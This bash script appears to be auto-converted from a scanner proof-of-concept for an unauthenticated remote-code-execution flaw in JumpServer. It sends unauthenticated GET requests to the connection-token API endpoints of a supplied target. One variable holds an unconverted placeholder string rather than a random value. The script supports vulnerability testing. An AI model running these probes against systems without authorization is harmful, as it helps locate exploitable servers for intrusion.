#!/bin/bash
# Converted from pocs\jumpserver-unauth-rce.yml

r1="randomLowercase(5)"

echo "Using ./bin/httpie.exe to run rule authentication0..."
./bin/httpie.exe GET "$1/api/v1/authentication/connection-token/"

echo "Using ./bin/httpie.exe to run rule authentication1..."
./bin/httpie.exe GET "$1/api/v1/authentication/connection-token/?user-only=$r1"

echo "Using ./bin/httpie.exe to run rule users0..."
./bin/httpie.exe GET "$1/api/v1/users/connection-token/"

echo "Using ./bin/httpie.exe to run rule users1..."
./bin/httpie.exe GET "$1/api/v1/users/connection-token/?user-only=$r1"
